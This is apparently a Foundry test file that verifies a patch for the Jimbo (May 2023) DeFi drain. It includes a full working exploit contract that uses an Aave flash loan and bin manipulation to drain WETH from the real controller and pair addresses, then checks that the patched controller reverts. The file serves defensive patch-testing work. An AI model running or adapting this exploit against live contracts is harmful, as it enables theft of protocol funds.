// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Jimbo (May 2023) LB rebalance drain.
//
// The fix (patch/fix.diff): shift() reverts when the active bin is above maxBin,
// instead of deploying anchor ETH just below that bin. The patched runtime in
// patch/runtime/<address>.hex is the patched source compiled with the on-chain
// contract's compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2023-05-Jimbo_exp --match-path test/Jimbo_patch.sol -vv

interface IJimboController {
    function shift() external;
    function reset() external;
    function anchorBin() external view returns (uint24);
    function triggerBin() external view returns (uint24);
}

interface IJimboControllerExt {
    function shift() external returns (bool);
    function floorBin() external view returns (uint24);
    function anchorBin() external view returns (uint24);
    function triggerBin() external view returns (uint24);
    function maxBin() external view returns (uint24);
}

interface ILBPair {
    function getActiveId() external view returns (uint24 activeId);

    function getBin(uint24 id) external view returns (uint128 binReserveX, uint128 binReserveY);

    function getSwapIn(uint128 amountOut, bool swapForY)
        external
        view
        returns (uint128 amountIn, uint128 amountOutLeft, uint128 fee);
}

interface ILBRouter {
    enum Version {
        V1,
        V2,
        V2_1
    }

    struct LiquidityParameters {
        IERC20 tokenX;
        IERC20 tokenY;
        uint256 binStep;
        uint256 amountX;
        uint256 amountY;
        uint256 amountXMin;
        uint256 amountYMin;
        uint256 activeIdDesired;
        uint256 idSlippage;
        int256[] deltaIds;
        uint256[] distributionX;
        uint256[] distributionY;
        address to;
        address refundTo;
        uint256 deadline;
    }

    struct Path {
        uint256[] pairBinSteps;
        Version[] versions;
        IERC20[] tokenPath;
    }

    function addLiquidity(LiquidityParameters calldata liquidityParameters)
        external
        returns (
            uint256 amountXAdded,
            uint256 amountYAdded,
            uint256 amountXLeft,
            uint256 amountYLeft,
            uint256[] memory depositIds,
            uint256[] memory liquidityMinted
        );

    function swapExactTokensForNATIVE(
        uint256 amountIn,
        uint256 amountOutMinNATIVE,
        Path memory path,
        address payable to,
        uint256 deadline
    ) external returns (uint256 amountOut);

    function swapNATIVEForExactTokens(uint256 amountOut, Path memory path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory amountsIn);
}

/// The DeFiHackLabs attack from test/Jimbo_exp.sol, moved into its own contract
/// so it can run against both the original and the etched controller.
contract JimboAttacker {
    IJimboController constant controller = IJimboController(0x271944d9D8CA831F7c0dBCb20C4ee482376d6DE7);
    ILBPair constant pair = ILBPair(0x16a5D28b20A3FddEcdcaf02DF4b3935734df1A1f);
    ILBRouter constant router = ILBRouter(0xb4315e873dBcf96Ffd0acd8EA43f689D8c20fB30);
    IAaveFlashloan constant pool = IAaveFlashloan(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
    WETH9 constant weth = WETH9(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
    IERC20 constant Jimbo = IERC20(0xC3813645Ad2Ea0AC9D4d72D77c3755ac3B819e38);

    function run() external {
        weth.approve(address(pool), type(uint256).max);

        address[] memory assets = new address[](1);
        uint256[] memory amounts = new uint256[](1);
        uint256[] memory modes = new uint256[](1);

        assets[0] = address(weth);
        amounts[0] = 10_000 ether;
        modes[0] = 0;

        pool.flashLoan(address(this), assets, amounts, modes, address(0), abi.encodePacked(uint16(0x3230)), 0);
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata,
        uint256[] calldata,
        address,
        bytes calldata
    ) external returns (bool) {
        weth.approve(address(router), type(uint256).max);
        Jimbo.approve(address(router), type(uint256).max);
        weth.withdraw(10_000 ether);

        uint256[] memory steps = new uint256[](1);
        ILBRouter.Version[] memory version = new ILBRouter.Version[](1);
        IERC20[] memory tokenPath = new IERC20[](2);

        steps[0] = 100;
        version[0] = ILBRouter.Version.V2_1;
        tokenPath[0] = IERC20(address(weth));
        tokenPath[1] = Jimbo;

        ILBRouter.Path memory path = ILBRouter.Path(steps, version, tokenPath);
        router.swapNATIVEForExactTokens{value: 10 ether}(1 ether, path, address(this), block.timestamp + 100);

        uint24 activeId = pair.getActiveId();
        uint256 amount1 = Jimbo.balanceOf(address(this));

        int256[] memory deltaIds = new int256[](1);
        uint256[] memory distributionX = new uint256[](1);
        uint256[] memory distributionY = new uint256[](1);

        deltaIds[0] = int256(uint256(uint24((1 << 23) - 1) - activeId));
        distributionX[0] = 1e18;
        distributionY[0] = 0;

        router.addLiquidity(
            ILBRouter.LiquidityParameters(
                Jimbo,
                IERC20(address(weth)),
                100,
                amount1,
                0,
                0,
                0,
                activeId,
                0,
                deltaIds,
                distributionX,
                distributionY,
                address(this),
                address(this),
                block.timestamp + 100
            )
        );

        activeId = pair.getActiveId();
        uint24 triggerBin = controller.triggerBin();
        uint256 amountOut = 0;
        for (uint24 i = activeId; i <= triggerBin; ++i) {
            (uint128 binReserveX,) = pair.getBin(i);
            amountOut += binReserveX;
        }

        router.swapNATIVEForExactTokens{value: address(this).balance}(
            amountOut + 1, path, address(this), block.timestamp + 100
        );
        activeId = pair.getActiveId();
        triggerBin = controller.triggerBin();
        require(activeId > triggerBin, "not above triggerBin");

        controller.shift();

        amountOut = 0;
        for (uint24 j = 0; j <= 50; ++j) {
            (uint128 binReserveX,) = pair.getBin(j + activeId);
            amountOut += binReserveX;
        }
        router.swapNATIVEForExactTokens{value: address(this).balance}(
            amountOut + 1, path, address(this), block.timestamp + 100
        );

        require(pair.getActiveId() == 8_388_607, "wrong");

        Jimbo.transfer(address(controller), 100);
        controller.shift();

        uint24 anchorBin = controller.anchorBin();

        path.tokenPath[1] = path.tokenPath[0];
        path.tokenPath[0] = Jimbo;

        while (pair.getActiveId() >= anchorBin) {
            amountOut = 0;
            for (uint24 j = pair.getActiveId(); j >= anchorBin; --j) {
                (, uint128 binReserveY) = pair.getBin(j);
                amountOut += binReserveY;
            }
            (uint256 amountIn,,) = pair.getSwapIn(uint128(amountOut), true);
            router.swapExactTokensForNATIVE(amountIn + 1, 0, path, payable(this), block.timestamp + 100);
        }

        require(pair.getActiveId() < anchorBin, "wrong2");

        controller.reset();

        activeId = pair.getActiveId();
        amountOut = 0;
        for (uint24 j = 0; j <= 50; ++j) {
            (uint128 binReserveX,) = pair.getBin(j + activeId);
            amountOut += binReserveX;
        }
        path.tokenPath[0] = path.tokenPath[1];
        path.tokenPath[1] = Jimbo;

        router.swapNATIVEForExactTokens{value: address(this).balance}(
            amountOut + 1, path, address(this), block.timestamp + 100
        );

        Jimbo.transfer(address(controller), 100);
        controller.shift();

        path.tokenPath[1] = path.tokenPath[0];
        path.tokenPath[0] = Jimbo;

        router.swapExactTokensForNATIVE(Jimbo.balanceOf(address(this)), 0, path, payable(this), block.timestamp + 100);

        weth.deposit{value: address(this).balance}();

        return true;
    }

    receive() external payable {}
}

contract JimboPatchTest is Test {
    uint256 constant EXPECTED_PROFIT = 359159895096274769656;

    IJimboControllerExt constant controller = IJimboControllerExt(0x271944d9D8CA831F7c0dBCb20C4ee482376d6DE7);
    ILBPair constant pair = ILBPair(0x16a5D28b20A3FddEcdcaf02DF4b3935734df1A1f);
    ILBRouter constant router = ILBRouter(0xb4315e873dBcf96Ffd0acd8EA43f689D8c20fB30);
    WETH9 constant weth = WETH9(0x82aF49447D8a07e3bd95BD0d56f35241523fBab1);
    IERC20 constant jimbo = IERC20(0xC3813645Ad2Ea0AC9D4d72D77c3755ac3B819e38);

    string constant PATCHED_RUNTIME = "patch/runtime/0x271944d9d8ca831f7c0dbcb20c4ee482376d6de7.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 95_144_404);
    }

    function _applyPatch() internal {
        vm.etch(address(controller), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _protocolWeth() internal view returns (uint256) {
        return weth.balanceOf(address(pair)) + weth.balanceOf(address(controller));
    }

    /// Control: the same attack on the original controller drains protocol WETH.
    function test_vulnerable_exploitDrainsWeth() public {
        uint256 protoBefore = _protocolWeth();
        JimboAttacker attacker = new JimboAttacker();
        attacker.run();

        uint256 profit = weth.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH", profit, 18);
        emit log_named_decimal_uint("vulnerable: protocol WETH lost", protoBefore - _protocolWeth(), 18);
        assertEq(profit, EXPECTED_PROFIT, "vulnerable run should keep 359.16 WETH");
        assertLt(_protocolWeth(), protoBefore, "protocol WETH should fall");
    }

    /// The same attack on the patched controller reverts at the ceiling shift.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 protoBefore = _protocolWeth();
        uint24 floorBefore = controller.floorBin();
        uint24 anchorBefore = controller.anchorBin();
        uint24 triggerBefore = controller.triggerBin();
        uint24 maxBefore = controller.maxBin();

        JimboAttacker attacker = new JimboAttacker();
        vm.expectRevert(bytes("active bin out of range"));
        attacker.run();

        emit log_named_decimal_uint("patched: protocol WETH", _protocolWeth(), 18);
        assertEq(_protocolWeth(), protoBefore, "flash loan must roll protocol WETH back");
        assertEq(weth.balanceOf(address(attacker)), 0, "attacker keeps nothing");
        assertEq(controller.floorBin(), floorBefore);
        assertEq(controller.anchorBin(), anchorBefore);
        assertEq(controller.triggerBin(), triggerBefore);
        assertEq(controller.maxBin(), maxBefore);
    }

    /// An ordinary shift, with the active bin still inside maxBin, still rebalances.
    function test_patched_shiftInsideRangeStillRebalances() public {
        _applyPatch();
        vm.deal(address(this), 8_000 ether);

        uint24 triggerBin = controller.triggerBin();
        uint24 maxBefore = controller.maxBin();
        uint256 protoBefore = _protocolWeth();
        uint256 ethBefore = address(this).balance;
        emit log_named_uint("fork: active", pair.getActiveId());
        emit log_named_uint("fork: floor", controller.floorBin());
        emit log_named_uint("fork: anchor", controller.anchorBin());
        emit log_named_uint("fork: trigger", triggerBin);
        emit log_named_uint("fork: max", maxBefore);

        uint24 activeId = pair.getActiveId();
        uint256 amountOut = 0;
        for (uint24 i = activeId; i <= triggerBin; ++i) {
            (uint128 binReserveX,) = pair.getBin(i);
            amountOut += binReserveX;
        }

        router.swapNATIVEForExactTokens{value: address(this).balance}(
            amountOut + 1, _buyPath(), address(this), block.timestamp + 100
        );

        uint24 active = pair.getActiveId();
        emit log_named_uint("honest: active after buy", active);
        assertGt(active, triggerBin, "price crossed the trigger");
        assertLe(active, maxBefore, "price stayed inside the protocol range");
        assertGt(jimbo.balanceOf(address(this)), 0, "buyer received JIMBO");

        assertTrue(controller.shift(), "in-range shift should run");

        emit log_named_uint("honest: floor", controller.floorBin());
        emit log_named_uint("honest: anchor", controller.anchorBin());
        emit log_named_uint("honest: max", controller.maxBin());
        emit log_named_decimal_uint("honest: protocol WETH", _protocolWeth(), 18);

        assertTrue(
            controller.anchorBin() == active - 1 || controller.anchorBin() == active - 5,
            "anchors sit just below the active bin"
        );
        assertEq(controller.maxBin(), active + 50, "JIMBO range is redeployed from the active bin");
        assertLe(controller.anchorBin(), maxBefore, "anchors were not moved to the ceiling");
        assertGt(_protocolWeth(), protoBefore, "the buyer's ETH joined protocol liquidity");
        assertLt(address(this).balance, ethBefore, "the buyer paid ETH");
        assertEq(weth.balanceOf(address(this)), 0, "the buyer was not paid in WETH");
    }

    function _buyPath() internal view returns (ILBRouter.Path memory path) {
        uint256[] memory steps = new uint256[](1);
        ILBRouter.Version[] memory version = new ILBRouter.Version[](1);
        IERC20[] memory tokenPath = new IERC20[](2);
        steps[0] = 100;
        version[0] = ILBRouter.Version.V2_1;
        tokenPath[0] = IERC20(address(weth));
        tokenPath[1] = jimbo;
        path = ILBRouter.Path(steps, version, tokenPath);
    }

    receive() external payable {}
}
